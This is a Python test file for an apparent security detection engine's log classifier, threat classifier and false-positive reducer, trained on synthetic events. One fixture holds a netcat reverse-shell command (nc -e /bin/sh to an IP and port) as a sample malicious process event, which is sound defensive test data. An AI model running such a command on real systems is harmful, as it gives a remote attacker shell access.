import pytest

from ai_engine.false_positive_reducer import FalsePositiveReducer, extract_detection_features
from ai_engine.features import extract_event_features
from ai_engine.log_classifier import LogClassifier
from ai_engine.threat_classifier import ThreatClassifier

_NOISE = {
    "source": "system", "severity": "info", "risk_score": 5, "mitre_mapping": [],
    "description": "routine", "timestamp": "2026-07-28T10:00:00Z",
}
_NOTABLE = {
    "source": "process", "severity": "critical", "risk_score": 95,
    "mitre_mapping": [{"confidence": "high"}], "description": "reverse shell",
    "timestamp": "2026-07-28T10:00:00Z",
    "process": {"name": "nc", "cmdline": ["nc", "-e", "/bin/sh", "1.2.3.4", "4444"]},
}
_PERSIST = {
    "source": "file", "severity": "medium", "risk_score": 70,
    "mitre_mapping": [{"confidence": "high"}], "description": "persistence write",
    "timestamp": "2026-07-28T10:00:00Z",
}


def _repeated_features(event, n):
    return [extract_event_features(event) for _ in range(n)]


class TestLogClassifier:
    def test_predict_before_fit_raises(self):
        with pytest.raises(RuntimeError):
            LogClassifier().predict(extract_event_features(_NOISE))

    def test_separates_noise_from_notable(self):
        X = _repeated_features(_NOISE, 30) + _repeated_features(_NOTABLE, 30)
        y = ["noise"] * 30 + ["notable"] * 30
        clf = LogClassifier()
        clf.fit(X, y)

        label, confidence = clf.predict(extract_event_features(_NOTABLE))
        assert label == "notable"
        assert confidence > 0.8

        label, confidence = clf.predict(extract_event_features(_NOISE))
        assert label == "noise"
        assert confidence > 0.8

    def test_feature_importances_cover_full_schema(self):
        X = _repeated_features(_NOISE, 20) + _repeated_features(_NOTABLE, 20)
        y = ["noise"] * 20 + ["notable"] * 20
        clf = LogClassifier()
        clf.fit(X, y)
        importances = clf.feature_importances()
        assert abs(sum(importances.values()) - 1.0) < 1e-6

    def test_save_and_load_round_trip(self, tmp_path):
        X = _repeated_features(_NOISE, 20) + _repeated_features(_NOTABLE, 20)
        y = ["noise"] * 20 + ["notable"] * 20
        clf = LogClassifier()
        clf.fit(X, y)
        path = tmp_path / "log.joblib"
        clf.save(path)
        loaded = LogClassifier.load(path)
        assert loaded.predict(extract_event_features(_NOTABLE))[0] == "notable"


class TestThreatClassifier:
    def test_predict_before_fit_raises(self):
        with pytest.raises(RuntimeError):
            ThreatClassifier().predict(extract_event_features(_NOISE))

    def test_separates_three_categories(self):
        X = _repeated_features(_NOISE, 30) + _repeated_features(_NOTABLE, 30) + _repeated_features(_PERSIST, 30)
        y = ["benign"] * 30 + ["reverse_shell"] * 30 + ["persistence"] * 30
        clf = ThreatClassifier()
        clf.fit(X, y)

        assert clf.predict(extract_event_features(_NOTABLE))[0] == "reverse_shell"
        assert clf.predict(extract_event_features(_PERSIST))[0] == "persistence"
        assert clf.predict(extract_event_features(_NOISE))[0] == "benign"

    def test_confidence_is_high_on_separable_data(self):
        X = _repeated_features(_NOISE, 30) + _repeated_features(_NOTABLE, 30)
        y = ["benign"] * 30 + ["reverse_shell"] * 30
        clf = ThreatClassifier()
        clf.fit(X, y)
        _, confidence = clf.predict(extract_event_features(_NOTABLE))
        assert confidence > 0.8

    def test_save_and_load_round_trip(self, tmp_path):
        X = _repeated_features(_NOISE, 20) + _repeated_features(_NOTABLE, 20)
        y = ["benign"] * 20 + ["reverse_shell"] * 20
        clf = ThreatClassifier()
        clf.fit(X, y)
        path = tmp_path / "threat.joblib"
        clf.save(path)
        loaded = ThreatClassifier.load(path)
        assert loaded.predict(extract_event_features(_NOTABLE))[0] == "reverse_shell"


class TestFalsePositiveReducer:
    def test_predict_before_fit_raises(self):
        with pytest.raises(RuntimeError):
            FalsePositiveReducer().predict_fp_probability({})

    def test_separates_likely_tp_from_likely_fp(self):
        tp = {
            "severity": "critical", "risk_score": 95, "mitre_mapping": [{"confidence": "high"}],
            "engine": "behavior", "evidence": [{}] * 6, "category": "reverse_shell",
            "timestamp": "2026-07-28T10:00:00Z",
        }
        fp = {
            "severity": "low", "risk_score": 20, "mitre_mapping": [{"confidence": "low"}],
            "engine": "rule", "evidence": [{}], "category": "dns_tunneling",
            "timestamp": "2026-07-28T10:00:00Z",
        }
        X = [extract_detection_features(tp) for _ in range(20)] + [extract_detection_features(fp) for _ in range(20)]
        y = ["true_positive"] * 20 + ["false_positive"] * 20
        reducer = FalsePositiveReducer()
        reducer.fit(X, y)

        assert reducer.predict_fp_probability(tp) < 0.3
        assert reducer.predict_fp_probability(fp) > 0.7

    def test_extract_detection_features_never_raises_on_empty_dict(self):
        features = extract_detection_features({})
        assert isinstance(features, dict)

    def test_save_and_load_round_trip(self, tmp_path):
        tp = {"severity": "critical", "risk_score": 95, "mitre_mapping": [], "engine": "rule", "evidence": [], "category": "port_scanning"}
        fp = {"severity": "low", "risk_score": 10, "mitre_mapping": [], "engine": "rule", "evidence": [], "category": "port_scanning"}
        X = [extract_detection_features(tp) for _ in range(15)] + [extract_detection_features(fp) for _ in range(15)]
        y = ["true_positive"] * 15 + ["false_positive"] * 15
        reducer = FalsePositiveReducer()
        reducer.fit(X, y)
        path = tmp_path / "fp.joblib"
        reducer.save(path)
        loaded = FalsePositiveReducer.load(path)
        assert loaded.predict_fp_probability(tp) < loaded.predict_fp_probability(fp)
